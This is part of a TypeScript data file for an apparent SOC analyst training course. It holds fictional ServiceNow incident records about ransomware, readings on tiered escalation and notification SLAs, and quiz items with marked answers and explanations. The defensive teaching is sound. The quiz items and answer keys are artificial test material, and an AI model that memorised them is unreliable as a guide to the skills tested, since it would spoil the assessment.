            "servicenow.table": "incident",
            "servicenow.number": "INC0049188",
            "servicenow.state": "2",
            "servicenow.priority": "1",
            "servicenow.impact": "1",
            "servicenow.urgency": "1",
            "servicenow.category": "Security Incident",
            "servicenow.subcategory": "Malware",
            "servicenow.short_description": "Acme Corp: active malware on WS-FINANCE-042",
            "servicenow.cmdb_ci": "WS-FINANCE-042",
            "servicenow.assigned_to": "r.cohen",
            "servicenow.assignment_group": "MSSP SOC Tier 1",
            "servicenow.opened_at": "2026-06-24 09:14:00",
            "servicenow.sys_created_on": "2026-06-24 09:14:00",
            "servicenow.work_notes": "2026-06-24 09:32:00 - r.cohen (Work notes)\nPhoned the Acme Corp security on-call line. Informed client of active malware infection on WS-FINANCE-042, confirmed host isolation, asked client to start its internal IR protocol. Task SLA 'Acme P1 client call 15m' (planned end 09:29:00) breached.\n\n2026-06-24 09:32:00 - t.brooks (Work notes)\nAcknowledged the P1 backup page, 18 minutes after confirmation. r.cohen is now free and placing the client call.\n\n2026-06-24 09:20:00 - soc.automation (Work notes)\nP1 backup page sent to t.brooks: no client call logged yet.\n\n2026-06-24 09:14:00 - r.cohen (Work notes)\nP1 confirmed. I am on a call with another client (INC0049181) and cannot place the Acme call yet.",
            "servicenow.sys_updated_on": "2026-06-24 09:32:00",
          },
        } as TelemetryEvent,
        questions: [
          {
            question:
              "Read the work notes in time order. Which corrective action would most directly have prevented this breach?",
            options: [
              "Coach r.cohen to check the queue more often, since the P1 sat unnoticed in the queue during the shift",
              "Auto-page an on-call lead if no P1 call is logged by about minute 12, before the 15-minute limit",
              "Move P1 notices from phone to email, so a busy analyst can send them in between other client calls",
              "Raise the P1 notification SLA to 20 minutes, since the backup analyst needed 18 minutes to respond",
            ],
            answer: 1,
            explanation:
              "The log shows a chain failure, not a monitoring failure: r.cohen was busy on another client's call, and the backup page to t.brooks went unacknowledged until minute 18. Reading 3's corrective action targets exactly this gap: page the on-call lead automatically if no P1 call is logged within 12 minutes. Coaching r.cohen misreads the log, because the P1 was not missed; the analyst was occupied. Switching P1 to email contradicts Reading 2, where P1 requires a phone call because email can sit unread. Relaxing the SLA hides the process gap instead of fixing it.",
            xp: 15,
          },
          {
            question:
              "Using the incident confirmation time in the log and the P1 notification limit, by what UTC time did the client call have to be made to meet the SLA?",
            options: ["09:26 UTC", "09:32 UTC", "09:29 UTC", "09:47 UTC"],
            answer: 2,
            explanation:
              "The P1 clock starts at confirmation: opened_at 09:14 + 15 minutes = 09:29 UTC, the planned end the task SLA shows. The call went out at 09:32 (the newest work note), 3 minutes late, and even a 3-minute breach is a breach. “09:32” is the actual send time, not the deadline. “09:26” is the 12-minute auto-page point from Reading 3's corrective action. “09:47” wrongly starts the 15 minutes from the send time instead of from confirmation.",
            xp: 15,
          },
        ],
      },
      // ── Analyst Choice — Customer SLA Notification ────────────────────────────
      {
        type: "analyst_choice" as const,
        id: "cc-ac1",
        heading: "Verdict: Work It Alone or Escalate?",
        scenario: "18:07 UTC. You are a Tier 1 analyst at an MSSP. Your client GlobalFinance Inc. experienced a confirmed ransomware detection on one workstation. The endpoint was isolated by EDR at 18:04 UTC. The first malicious process ran about 6 minutes before isolation. No file encryption was confirmed by EDR (the ransomware was caught before encryption started). Your MSSP contract with GlobalFinance defines P1 (Critical) to include any confirmed ransomware detection on a client endpoint, and states: 'P1 incidents must be communicated to the client within 15 minutes of confirmation.' The detection was confirmed when EDR isolated the host. Your runbook: a P1 client notice needs the Tier 2 lead's approval before the call. It is now 18:07 UTC. Which verdict fits what you do now?",
        event: {
          id: "evt-cc-ac-001",
          ts: "2026-06-19T18:07:22.000Z",
          source: "itsm" as const,
          vendor: "ServiceNow ITSM",
          event_type: "ticket_update" as const,
          severity: "critical" as const,
          hostname: "WKSTN-GF-FINANCE-07",
          user_email: "d.levy@globalfinance.example",
          description: "Ransomware detected and isolated pre-encryption. SLA notification clock started at 18:04",
          mitre_technique: "T1486",
          mitre_tactic: "Impact",
          raw: {
            "servicenow.table": "incident",
            "servicenow.number": "INC0051206",
            "servicenow.state": "2",
            "servicenow.priority": "1",
            "servicenow.impact": "1",
            "servicenow.urgency": "1",
            "servicenow.category": "Security Incident",
            "servicenow.subcategory": "Ransomware",
            "servicenow.short_description": "Ransom:Win64/BlackCat.B detected on WKSTN-GF-FINANCE-07, host isolated by EDR",
            "servicenow.cmdb_ci": "WKSTN-GF-FINANCE-07",
            "servicenow.caller_id": "d.levy",
            "servicenow.assignment_group": "MSSP SOC Tier 1",
            "servicenow.opened_at": "2026-06-19 18:04:00",
            "servicenow.sys_created_on": "2026-06-19 18:04:00",
            "servicenow.work_notes": "2026-06-19 18:04:00 - soc.automation (Work notes)\nEDR isolated the host. Threat Ransom:Win64/BlackCat.B, no encryption observed. First malicious process 6 minutes before isolation.",
            "servicenow.sys_updated_on": "2026-06-19 18:07:22",
          },
        },
        correct_verdict: "escalate",
        explanation: "Escalation to the Tier 2 lead on shift and immediate start of the SLA notification process is correct. The detection is real, but your runbook says a P1 client notice needs the lead's approval, so working it alone as a true positive is not enough. The clock started at 18:04 (opened_at), so the call is due by 18:19 and fewer than 12 minutes remain. Even though the ransomware was stopped before encryption, a confirmed ransomware detection on a client endpoint IS a P1 (Critical) incident under this contract: the fact that encryption was prevented does not downgrade the classification. The right sequence: (1) Start drafting the client notification now; (2) Alert the Tier 2 lead so they can approve it, then make the call; (3) Document the timeline precisely because the client will ask. Waiting until you know more risks SLA breach: the contract says 'within 15 minutes of confirmation', not 'within 15 minutes of fully understanding the scope'.",
        fp_trap: "Because no files were encrypted and the host was isolated 6 minutes after the first malicious process, it is tempting to classify this as Informational or wait for more information before notifying the client. But MSSP contracts are precise: under this one, P1 (Critical) = any confirmed ransomware detection, period. The containment outcome (good news) is included in the notification. It is not a reason to delay or skip it.",
        xp: 30,
      },
    ],
  },

  // ─── Room 4: Escalation Procedures ──────────────────────────────────────────
  {
    id: "escalation-procedures",
    title: "Escalation Procedures",
    description:
      "Understand when and how to escalate security incidents through the SOC tier structure, from initial Tier 1 triage all the way to external parties like CISA and law enforcement.",
    difficulty: "intermediate",
    category: "SOC Operations",
    estimatedMinutes: 35,
    xp: 130,
    icon: "🚨",
    prerequisites: ["alert-triage", "incident-response-methodology"],
    tasks: [
      // ── Reading 1 ─────────────────────────────────────────────────────────
      {
        type: "reading",
        id: "esc-read-1",
        heading: "The SOC Tier Structure: Tier 1, 2, and 3 Explained",
        content:
          `Think of a hospital emergency department. When you walk in with a potential emergency, a **triage nurse** (the first person you see) does a quick assessment: How serious is this? Can we handle it here, or does this patient need a specialist? Most patients are treated by general ER doctors. The complex cases go to specialists. The rarest, most critical cases may go to the Chief of Surgery or be transferred to a specialized trauma center.\n\n` +
          `A SOC uses the same principle. The **tier structure** distributes work by complexity and expertise:\n\n` +
          `**Tier 1: Triage and Initial Analysis**\n\n` +
          `Tier 1 analysts are the triage nurses of the SOC. Their primary job is to monitor the SIEM (security information and event management) alert queue, perform initial investigation, and make a quick determination: Is this a real threat or a false positive? Does this need more investigation?\n\n` +
          `Tier 1 responsibilities:\n` +
          `- Monitor the SIEM alert queue continuously\n` +
          `- Review and categorize incoming alerts (true positive, false positive, benign)\n` +
          `- Perform initial triage: look up IOCs (indicators of compromise) in threat intelligence, review the alert context, check if the affected system is a known sensitive system\n` +
          `- Close clear false positives with documentation\n` +
          `- Create incident tickets for confirmed or suspected malicious activity\n` +
          `- Escalate confirmed or complex incidents to Tier 2\n\n` +
          `Tier 1 analysts typically work with predefined playbooks: step-by-step guides for investigating each type of alert. They don't have the authority to take high-impact actions like isolating servers or engaging law enforcement.\n\n` +
          `**Tier 2: Deep Investigation**\n\n` +
          `Tier 2 analysts receive escalated incidents from Tier 1 and conduct in-depth forensic investigation. They have more experience, deeper technical skills, and broader access to security tools.\n\n` +
          `Tier 2 responsibilities:\n` +
          `- Deep-dive forensic analysis of compromised systems\n` +
          `- Malware analysis (static and dynamic)\n` +
          `- Correlation of activity across multiple systems to understand attack scope\n` +
          `- Host isolation authority: they can approve isolating endpoints from the network\n` +
          `- Communication with system owners and IT teams\n` +
          `- Developing containment and remediation plans\n` +
          `- Escalating to Tier 3 when the incident exceeds their scope\n\n` +
          `**Tier 3: Threat Hunting and Forensics**\n\n` +
          `Tier 3 are the specialists: senior threat hunters, incident responders, and forensic experts. They handle the most complex investigations and proactively hunt for threats that haven't triggered any alerts yet.\n\n` +
          `Tier 3 responsibilities:\n` +
          `- Major incident response leadership\n` +
          `- Advanced malware reverse engineering\n` +
          `- Threat hunting across the environment\n` +
          `- Attribution research (which threat actor is this?)\n` +
          `- Developing new detection use cases based on findings\n` +
          `- Engagement with external parties (law enforcement, regulatory bodies, external IR firms)\n` +
          `- Executive communication during major incidents\n\n` +
          `The tier structure isn't about hierarchy for its own sake. It's about **efficiency and expertise matching**. If every alert went straight to Tier 3, the most experienced analysts would spend all day closing false positives. The tier structure ensures each analyst is working on problems matched to their skill level.`,
        checkpoint: {
          question: "A Tier 1 analyst confirms malware on a finance server and wants it cut off from the network. According to the reading, which role typically approves that isolation?",
          options: [
            "Tier 1, under its playbook",
            "Tier 2",
            "Tier 3, as incident lead",
            "The SOC manager",
          ],
          answer: 1,
          explanation:
            "The reading lists host isolation authority under Tier 2's responsibilities. Tier 1 works from predefined playbooks but does not have authority for high-impact actions such as isolating servers, so it escalates. Tier 3 leads major incidents and external engagement, but routine isolation approval sits with Tier 2. The reading does not assign isolation approval to the SOC manager.",
        },
      },
      // ── Question 1 ────────────────────────────────────────────────────────
      {
        type: "question",
        id: "esc-q1",
        question:
          "A Tier 1 analyst receives an alert about a single failed login attempt on a user account at 08:05. The playbook for this alert says that during the morning VPN rush many users mistype a password and retry once, and the log shows this user's retry succeeded. What should the analyst do?",
        options: [
          "Escalate to Tier 2, since any failed login could be the first event of a brute-force attack",
          "Escalate to Tier 3 for a forensic check that rules out account takeover before closure",
          "Note the playbook match in the ticket and close the alert yourself",
          "Ask the user to confirm the attempt was theirs, and keep the ticket open until they reply",
        ],
        answer: 2,
        explanation:
          "A single failed login that matches a pattern the playbook already explains is a “when NOT to escalate” case: Tier 1 documents the match and closes it. Escalating to Tier 2 on a single failure is over-escalation; a brute-force pattern would show many failures, not one retry. Tier 3 handles major incidents and hunting, not routine triage. Contacting the user adds delay and an open ticket for a pattern the playbook already explains.",
        xp: 15,
      },
      // ── Reading 2 ─────────────────────────────────────────────────────────
      {
        type: "reading",
        id: "esc-read-2",
        heading: "When to Escalate, When NOT to Escalate, and How to Do It Right",
        content:
          `Imagine a 911 emergency dispatcher. Their job is to route calls to the right resource: police, fire, ambulance, or sometimes, to explain to the caller that their situation doesn't actually require emergency services. A dispatcher who sends a fire truck to every call, whether it's a house fire or a cat in a tree, wastes resources and slows response to real emergencies. A dispatcher who under-routes and fails to send help to genuine emergencies can cost lives.\n\n` +
          `Escalation decisions work the same way. **Under-escalation** (keeping an incident at Tier 1 when it needs Tier 2 expertise) means the incident may not receive adequate response. **Over-escalation** (escalating every alert regardless of severity) floods Tier 2 with noise and trains them to deprioritize escalations from you.\n\n` +
          `**When to Escalate (Tier 1 → Tier 2)**\n\n` +
          `Escalate when:\n` +
          `- You have **confirmed malicious activity**, not just a suspicion, but clear evidence (a malicious file hash, confirmed C2 (command-and-control) communication, confirmed lateral movement)\n` +
          `- The **scope exceeds your authority**: you need to isolate a server, but Tier 1 doesn't have that authority\n` +
          `- The investigation requires **specialized skills or tools** you don't have access to\n` +
          `- Multiple systems are involved: this suggests an active campaign, not an isolated incident\n` +
          `- **Legal or regulatory implications** are likely (data breach with PII (personally identifiable information), ransomware, suspected insider threat)\n` +
          `- The incident involves **sensitive systems** (domain controllers, financial systems, C-suite executives' devices)\n` +
          `- You've been investigating for the time limit specified in your playbook (usually 30-60 minutes) and cannot reach a conclusion\n\n` +
          `These triggers are not a countdown. As soon as any of the first six applies, escalate right then. The playbook's time limit is only for the last case, when you still have no conclusion.\n\n` +
          `Domain controllers earn their place on that list. A domain controller is the server that checks logins and holds the accounts for a whole Windows domain, so an attacker who takes control of one can reach every machine in that domain. While an attack is spreading, whether the domain controller is still untouched tells responders how much time is left to contain it.\n\n` +
          `**When NOT to Escalate**\n\n` +
          `Do NOT escalate when:\n` +
          `- You have **confirmed it's a false positive** with clear evidence. Document and close it yourself\n` +
          `- The alert is **covered by a playbook you can execute** yourself\n` +
          `- The activity is **benign and explained** (a scheduled task, a known admin tool, a patch management process)\n` +
          `- You're escalating because you're **uncertain** but haven't done the investigation steps in the playbook yet: do your playbook first\n\n` +
          `**How to Escalate Effectively**\n\n` +
          `A bad escalation: "Hey, got a weird alert on ticket INC-2026-4892. Can you look at it?"\n\n` +
          `A good escalation includes:\n` +
          `1. **Incident ID and title**: So Tier 2 can find it immediately\n` +
          `2. **What you found**: A concise summary of your investigation and findings\n` +
          `3. **Why you're escalating**: Exactly what requires Tier 2 attention\n` +
          `4. **Timeline**: When did the activity start? When did you detect it?\n` +
          `5. **Affected systems**: Hostnames, IP addresses, user accounts\n` +
          `6. **IOCs discovered**: Malicious file hashes, IPs, domains\n` +
          `7. **Actions taken so far**: What have you already done?\n` +
          `8. **Recommended next steps**: What do you think Tier 2 should do? (They may disagree, but showing your thinking demonstrates competence)\n\n` +
          `**Escalation Bridges for Major Incidents**\n\n` +
          `For P1 (priority 1, the highest) incidents affecting many systems, an **escalation bridge** (a conference call or video meeting with all stakeholders) may be established. All relevant parties join: the SOC Tier 2/3 lead, the client's security team, IT operations, and sometimes legal and executive stakeholders. The bridge allows real-time coordination during the chaos of a major incident. Think of it as a war room: everyone in the same (virtual) room, working the problem together.`,
        checkpoint: {
          question: "Ten minutes into a playbook, you are unsure about an alert and would feel safer if Tier 2 took it. According to the reading, what should you do?",
          options: [
            "Escalate now, since an uncertain alert is safer in more experienced hands",
            "Close it as benign with a short note, since an unconfirmed alert does not justify a ticket",
            "Finish the remaining steps yourself, then decide from what they show",
            "Hand it to the next shift with your notes, so a fresh analyst can take a look at it",
          ],
          answer: 2,
          explanation:
            "The reading lists escalating out of uncertainty, before finishing your own playbook steps, as a “when NOT to escalate” case: do the playbook first. Escalating right away is the over-escalation that floods Tier 2 and teaches them to deprioritize you. Closing as benign skips the investigation; Tier 1 closes only clear false positives with evidence. Passing it to the next shift delays the investigation without adding anything.",
        },
      },
      // ── Question 2 ────────────────────────────────────────────────────────
      {
        type: "question",
        id: "esc-q2",
        question:
          "Ransomware is hitting 40 of a client's servers. The SOC's Tier 2/3 lead, the client's security team, IT operations and legal all need to make decisions at the same time. What does the reading recommend setting up?",
        options: [
          "A shared incident ticket in the client's ITSM, which each team updates in turn as it works",
          "An escalation bridge: a live call or war room where all parties coordinate in real time",
          "A formal Tier 1 to Tier 2 handover note listing status, IOCs and the actions taken so far",
          "An after-action review with all stakeholders to agree on the timeline and the action items",
        ],
        answer: 1,
        explanation:
          "For P1 incidents affecting many systems, the reading recommends an escalation bridge: a conference call or video meeting where the SOC leads, the client's security team, IT operations and sometimes legal and executives coordinate in real time. A shared ticket is updated in turn, which is too slow when decisions are needed simultaneously. A handover note moves the case between tiers but does not bring the stakeholders together. An after-action review happens after the incident, not during it.",
        xp: 15,
      },
      // ── Reading 3 ─────────────────────────────────────────────────────────
      {
        type: "reading",
        id: "esc-read-3",
        heading: "Escalating to External Parties and Staying Engaged After Escalation",
        content:
          `Some incidents are too big, too complex, or have legal implications that require bringing in parties outside your own organization. Knowing when and how to escalate externally is an advanced skill, but even Tier 1 analysts should understand when to alert their managers that external escalation may be needed.\n\n` +
          `**External Escalation Parties**\n\n` +
          `- **CISA (Cybersecurity and Infrastructure Security Agency)**: The US government's primary cybersecurity agency. Organizations in critical infrastructure (energy, healthcare, financial services, water, transportation) are expected to report significant cyber incidents to CISA. CISA can provide technical assistance, share threat intelligence, and coordinate with law enforcement.\n\n` +
          `- **FBI and Law Enforcement**: If an incident involves criminal activity (ransomware, financial fraud, espionage, child exploitation material discovered on a system), the FBI's Internet Crime Complaint Center (IC3) or local FBI field office may need to be notified. Law enforcement involvement affects how you handle evidence. You must preserve chain of custody.\n\n` +
          `- **National CERTs (Computer Emergency Response Teams)**: Most countries have a national CERT. In a cross-border incident, working with the relevant national CERT can help with attribution, blocking, and legal processes in other jurisdictions.\n\n` +
          `- **External Incident Response Firms**: Organizations that have been severely compromised may bring in specialist firms (like Mandiant, CrowdStrike Services, or Palo Alto Unit 42) for large-scale forensic investigation that exceeds the internal team's capacity.\n\n` +
          `- **Insurance Carrier**: If the organization has cyber insurance, the insurance carrier must typically be notified promptly after a significant incident. Many carriers have their own IR firms they will deploy. Failing to notify in time can invalidate the claim.\n\n` +
          `- **Regulatory Bodies**: Depending on the industry, incidents may need to be reported to regulators, the SEC, FTC, state attorneys general, GDPR supervisory authorities in EU, and others. Each has specific notification timelines (GDPR: 72 hours to the supervisory authority; some US state laws require notice to the state attorney general within 14 business days; US public companies file within four business days of deciding an incident is material).\n\n` +
          `**Staying Engaged After Escalation**\n\n` +
          `One of the most common mistakes junior analysts make after escalating is mentally disengaging from the incident. "I handed it off, someone else is dealing with it now." This is wrong for several reasons:\n\n` +
          `- **You have context no one else does**: You investigated this first. You know what the alert looked like, what you checked, what seemed unusual. That context is valuable even after escalation.\n` +
          `- **Tier 2 may have questions**: Be available to answer them. Don't disappear into your other alerts and become unreachable.\n` +
          `- **You should be learning**: Watching how Tier 2 handles the investigation and what they find is one of the best learning opportunities in a SOC. Stay involved as an observer if they'll allow it.\n` +
          `- **Handover your notes, not the incident**: Hand over the context, but remain a resource. The incident belongs to the whole team until it's closed.\n\n` +
          `**24/7 Escalation Contacts and Runbooks**\n\n` +
          `Every SOC must maintain a current, tested escalation contact list covering:\n` +
          `- Tier 2 on-call rotation (with backup contacts)\n` +
          `- SOC Manager (24/7 reachable)\n` +
          `- Legal counsel (after-hours emergency contact)\n` +
          `- Cyber insurance carrier (24/7 incident hotline)\n` +
          `- Key client security contacts\n` +
          `- External IR firm retainer contact\n\n` +
          `These contacts must be tested quarterly: a phone number that's been disconnected for six months is worthless at 2am during a ransomware outbreak. Runbooks (step-by-step procedural guides) for each escalation scenario ensure that even a brand-new analyst can follow the correct process under pressure.`,
      },
      // ── Question 3 ────────────────────────────────────────────────────────
      {
        type: "question",
        id: "esc-q3",
        question:
          "A Tier 1 analyst confirms active ransomware spreading across 12 endpoints. The analyst escalates to Tier 2. After handing over the ticket, what should the Tier 1 analyst do?",
        options: [
          "Return to other alerts and leave the case alone, since Tier 2 now owns it and has the full ticket",
          "Stay reachable for Tier 2's questions, watch for related alerts, and follow how the case develops",
          "Phone the client with the ransomware details now, since early notice outranks the escalation chain",
          "Give Tier 2 only the confirmed conclusion, keeping uncertain early findings out of the handover",
        ],
        answer: 1,
        explanation:
          "Reading 3 says to hand over your notes, not the incident: the first analyst has context nobody else has, Tier 2 may have questions, and following the case is a learning opportunity. Ransomware campaigns also tend to trigger related alerts. Mentally disengaging once Tier 2 owns the case is the common mistake the reading warns about. Phoning the client yourself bypasses the escalation chain and the agreed notification process. Holding back uncertain findings removes the context that makes your handover valuable; Tier 2 can judge it.",
        xp: 20,
      },
      // ── Log Analysis ──────────────────────────────────────────────────────
      {
        type: "log_analysis",
        id: "esc-log-1",
        heading: "Analyzing a Tier 1 to Tier 2 Escalation Event",
        context:
          "Below is the incident record as the SIEM pulls it from ServiceNow, moments after a Tier 1 analyst reassigned it from SOC Tier 1 to SOC Tier 2 (the work notes are newest first, times in UTC). Examine the escalation record carefully. Judge both what it contains and when it was sent, using the times in the work notes.",
        event: {
          id: "evt-esc-001",
          vendor: "ServiceNow ITSM",
          ts: "2026-06-24T09:45:00.000Z",
          source: "itsm",
          event_type: "ticket_update",
          hostname: "TICKETING-SYS-01",
          severity: "critical",
          raw: {
            "servicenow.table": "incident",
            "servicenow.number": "INC0004892",
            "servicenow.state": "2",
            "servicenow.priority": "1",
            "servicenow.impact": "1",
            "servicenow.urgency": "1",
            "servicenow.category": "Security Incident",
            "servicenow.subcategory": "Ransomware",
            "servicenow.contact_type": "monitoring",
            "servicenow.short_description": "Confirmed Akira ransomware encryption on 12 FINANCE hosts, requires isolation authority",
            "servicenow.description":
              "Escalation reason: confirmed ransomware encryption on 12 hosts, requires isolation authority. Akira ransomware identified by EDR (akira.exe), staged with a Cobalt Strike Beacon (beacon_x64.dll). C2 traffic to 203.0.113.47:443. Tier 1 playbook exhausted.\nIOCs: akira.exe, 203.0.113.47, beacon_x64.dll, sha256:1cdaef0f9aa0119f255bb61080ca2d875a2847f27ca55bb1d32b2a89334cae40\nAnalyst notes: Ransomware appears to have originated from WS-FINANCE-042 (initial execution at 09:08 UTC) and spread laterally via SMB shares. All 12 affected hosts are on the FINANCE VLAN (10.10.5.0/24). Domain controller SRV-DC-01 is NOT yet affected. Recommend immediate VLAN isolation to contain spread before DC is compromised.",
            "servicenow.cmdb_ci": "WS-FINANCE-042",
            "servicenow.opened_by": "r.cohen",
            "servicenow.assignment_group": "SOC Tier 2",
            "servicenow.opened_at": "2026-06-24 09:17:00",
            "servicenow.sys_created_on": "2026-06-24 09:17:00",
            "servicenow.work_notes":
              "2026-06-24 09:45:00 - r.cohen (Work notes)\nReassigned from SOC Tier 1 to SOC Tier 2, severity P1. Isolation and firewall authority needed.\n\n2026-06-24 09:41:00 - r.cohen (Work notes)\nAttempted to block C2 IP 203.0.113.47: requires Tier 2 firewall authority.\n\n2026-06-24 09:38:00 - r.cohen (Work notes)\nIdentified 12 affected hosts via SIEM correlation.\n\n2026-06-24 09:32:00 - r.cohen (Work notes)\nClient notification sent (P1 SLA: 15 min from confirmation, 3 min breach).\n\n2026-06-24 09:17:00 - r.cohen (Work notes)\nAlert acknowledged at 09:12 UTC. IOCs looked up in threat intel: Akira ransomware confirmed at 09:14 UTC. Ticket opened.",
            "servicenow.sys_updated_on": "2026-06-24 09:45:00",
          },
        } as TelemetryEvent,
        questions: [
          {
            question:
              "Compare the 09:45 reassignment to SOC Tier 2 with the earlier times in the work notes. By the reading's escalation criteria, what is the main weakness of this escalation?",
            options: [
              "It came too early: Tier 1 should have finished blocking the C2 address before handing the case over",
              "It came too late: ransomware was confirmed at 09:14, yet Tier 2 was only engaged at 09:45",
              "It went to the wrong tier: a named ransomware family should go straight to Tier 3 for attribution",
              "It lacked detail: the record gives Tier 2 no IOCs or affected-host scope to start containment",
            ],
            answer: 1,
            explanation:
              "Threat intel confirmed Akira ransomware at 09:14. That met several escalation triggers at once: confirmed malicious activity, ransomware with legal implications, and a scope that needed isolation authority Tier 1 lacks. Yet the escalation went out at 09:45, leaving about half an hour of active spread to 12 hosts. The playbook's 30-60 minute limit gives no cover, because it applies only when you still have no conclusion. “Too early” is wrong because the record itself shows the C2 block needs Tier 2 firewall authority. Attribution is Tier 3 work, but escalation still runs Tier 1 → Tier 2, and containment comes first. “Lacked detail” misreads the record, which lists IOCs, 12 hosts, the VLAN and a recommendation.",
            xp: 20,
          },
          {
            question:
              "The analyst notes mention that 'Domain controller SRV-DC-01 is NOT yet affected.' Why is this information critical to include in the escalation?",
            options: [
              "It shows the attack is confined to workstations, so server-side checks can wait until containment ends",
              "The DC controls authentication for the whole domain, so its clean status sets how urgent the VLAN isolation is",
              "It allows the incident to be downgraded from P1, since the most critical server is still unaffected",
              "It shows the SMB spread is limited to the FINANCE VLAN, so no hosts outside it need monitoring",
            ],
            answer: 1,
            explanation:
              "Domain controllers are listed among the sensitive systems that drive escalation, because they control authentication for every account and system. An attacker who reaches a DC with domain-admin rights can push ransomware to every machine in the domain and destroy Active Directory itself, which makes recovery far harder. “NOT yet affected” tells Tier 2 there is still a window, which is why the analyst recommends immediate VLAN isolation. It does not mean servers can wait or that the P1 can be downgraded: 12 hosts are encrypting and the DC is the next prize. The FINANCE VLAN note describes where the spread is now, not a guarantee that it stops there.",
            xp: 25,
          },
        ],
      },
      // ── Analyst Choice — Escalation Tier Decision ─────────────────────────────
      {
        type: "analyst_choice" as const,
        id: "esc-ac1",
        heading: "Verdict: The 02:30 Night-Shift Case",
        scenario: "02:30 AM. You are a Tier-1 analyst on night shift and the only analyst on duty. You have opened the incident ticket for this case and matched the IOCs in threat intel. The EDR's automatic prevention policy is acting on affected hosts, and the SOAR record below shows where things stand. Calling your Tier-2 on-call now would mean waking them at 2:30 AM; the day shift starts at 07:00. Read the record. What is your verdict?",
        event: {
          id: "evt-esc-ac-001",
          ts: "2026-06-21T02:30:44.000Z",
          source: "soar" as const,
          vendor: "SOAR platform",
          event_type: "edr_alert" as const,
          severity: "critical" as const,
          hostname: "SOAR-CONSOLE-01",
          user_email: "night-analyst@mssp.com",
          description: "SOAR incident record for the night-shift case, status at 02:30",
          mitre_technique: "T1486",
          mitre_tactic: "Impact",
          raw: {
            "incident.type": "ransomware_active",
            "incident.confirmed_at": "2026-06-21T02:22:00Z",
            "escalation.affected_hosts_count": 12,
            "escalation.new_hosts_last_5min": 3,
            "escalation.isolation_completed": 7,
            "escalation.isolation_pending": 5,
            "escalation.c2_ip_blocked": false,
            "escalation.c2_ip": "203.0.113.47",
            "escalation.lateral_movement_active": true,
            "analyst.shift": "night",
            "analyst.tier": "T1",
            "analyst.on_shift_count": 1,
            "tier2.oncall.available": true,
            "tier2.oncall.name": "r.goldberg@mssp.com",
          },
        },
        correct_verdict: "escalate",
        explanation: "Escalate immediately, this meets several of the reading's escalation triggers at once: confirmed malicious activity (ransomware, which also carries legal implications), multiple systems involved and still spreading (3 new hosts in 5 minutes), and actions needed that exceed Tier-1 authority (isolating the 5 remaining and 3 new hosts, blocking the C2 address at the firewall). Tier-2 will: (1) take incident command; (2) approve and drive isolation and the C2 block; (3) trigger client and crisis communication; (4) begin forensic investigation. The concern about 'waking someone at 2:30 AM' is exactly the feeling that causes incidents to spiral. T2 on-call exists to be woken for this. Waiting for the 07:00 day shift would leave more than four hours of active encryption. 'EDR already isolated 7 hosts' is a good briefing to give T2, not a reason to delay the call.",
        fp_trap: "The EDR has already isolated 7 hosts and you have opened the ticket, so it can feel as if the situation is 'under control'. But 5 hosts are still connected, 3 new hosts just appeared, the C2 address is still reachable, and the actions that remain need authority Tier-1 does not hold. Solo analysts under pressure tend to underestimate scope. Escalation is not admitting failure. It is the correct process for a confirmed P1 ransomware incident.",
        xp: 35,
      },
    ],
  },
];

export default rooms;
